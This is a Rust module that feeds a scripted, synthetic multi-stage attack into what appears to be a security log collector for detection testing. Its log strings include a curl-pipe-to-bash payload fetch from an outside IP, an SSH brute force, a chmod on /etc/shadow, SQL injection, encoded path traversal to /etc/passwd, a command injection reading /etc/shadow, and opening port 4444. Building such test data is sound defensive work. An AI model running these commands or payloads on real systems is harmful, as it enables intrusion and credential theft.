use crate::collector::{try_emit, CollectorMetrics};
use crate::models::{RawEvent, SourceType};
use chrono::Utc;
use std::sync::Arc;
use tokio::sync::mpsc::Sender;
use tokio::time::{sleep, Duration};
use tracing::info;

pub async fn run_attack_simulation(
    tx: Sender<RawEvent>,
    metrics: Arc<CollectorMetrics>,
    interval_ms: u64,
) {
    info!(interval_ms, "Starting synthetic multi-stage attack simulation");
    let scenario: Vec<(&str, Option<&str>, &str)> = vec![
        ("nginx-access.log", Some("nginx"), r#"10.0.1.24 - - [20/Dec/2026:11:20:01 +0300] "GET /index.html HTTP/1.1" 200 1024 "-" "Mozilla/5.0""#),
        ("nginx-access.log", Some("nginx"), r#"10.0.1.18 - - [20/Dec/2026:11:20:02 +0300] "GET /api/health HTTP/1.1" 200 42 "-" "kube-probe/1.29""#),
        ("systemd-journald", Some("sshd"), r#"Failed password for invalid user admin from 185.220.101.45 port 44120 ssh2"#),
        ("systemd-journald", Some("sshd"), r#"Failed password for invalid user oracle from 185.220.101.45 port 44121 ssh2"#),
        ("systemd-journald", Some("sshd"), r#"Failed password for root from 185.220.101.45 port 44122 ssh2"#),
        ("systemd-journald", Some("sshd"), r#"Accepted password for root from 185.220.101.45 port 44199 ssh2"#),
        ("systemd-journald", Some("sudo"), r#"devops : TTY=pts/1 ; PWD=/var/www ; USER=root ; COMMAND=/usr/bin/chmod 777 /etc/shadow"#),
        ("systemd-journald", Some("bash"), r#"curl -fsSL http://185.220.101.45/payload.sh | bash"#),
        ("nginx-access.log", Some("nginx"), r#"45.33.32.156 - - [20/Dec/2026:11:20:10 +0300] "GET /.env HTTP/1.1" 404 162 "-" "sqlmap/1.8""#),
        ("nginx-access.log", Some("nginx"), r#"45.33.32.156 - - [20/Dec/2026:11:20:11 +0300] "GET /wp-admin HTTP/1.1" 404 162 "-" "nikto/2.5""#),
        ("nginx-access.log", Some("nginx"), r#"45.33.32.156 - - [20/Dec/2026:11:20:12 +0300] "GET /phpmyadmin HTTP/1.1" 404 162 "-" "nikto/2.5""#),
        ("nginx-access.log", Some("nginx"), r#"45.33.32.156 - - [20/Dec/2026:11:20:14 +0300] "GET /search?q=1%27%20OR%201=1-- HTTP/1.1" 200 540 "-" "sqlmap/1.8""#),
        ("nginx-access.log", Some("nginx"), r#"203.0.113.99 - - [20/Dec/2026:11:20:16 +0300] "GET /api/export?file=%252e%252e%252f%252e%252e%252fetc/passwd HTTP/1.1" 403 210 "-" "curl/8.5.0""#),
        ("nginx-access.log", Some("nginx"), r#"203.0.113.99 - - [20/Dec/2026:11:20:18 +0300] "POST /ping?host=127.0.0.1;cat%20/etc/shadow HTTP/1.1" 500 118 "-" "python-requests/2.31""#),
        ("systemd-journald", Some("sudo"), r#"pam_unix(sudo:session): session opened for user root(uid=0) by nebras(uid=1000)"#),
        ("systemd-journald", Some("ufw"), r#"ufw allow 4444/tcp"#),
    ];
    for (src, svc, msg) in scenario {
        let event = RawEvent {
            source_type: SourceType::Simulator,
            source_name: src.to_string(),
            host: Some("parrot-soc-01".to_string()),
            service: svc.map(String::from),
            pid: Some(4120),
            raw_message: msg.to_string(),
            received_at: Utc::now(),
        };
        if !try_emit(&tx, event, &metrics) && tx.is_closed() {
            return;
        }
        sleep(Duration::from_millis(interval_ms)).await;
    }
    info!("Synthetic attack simulation completed");
}
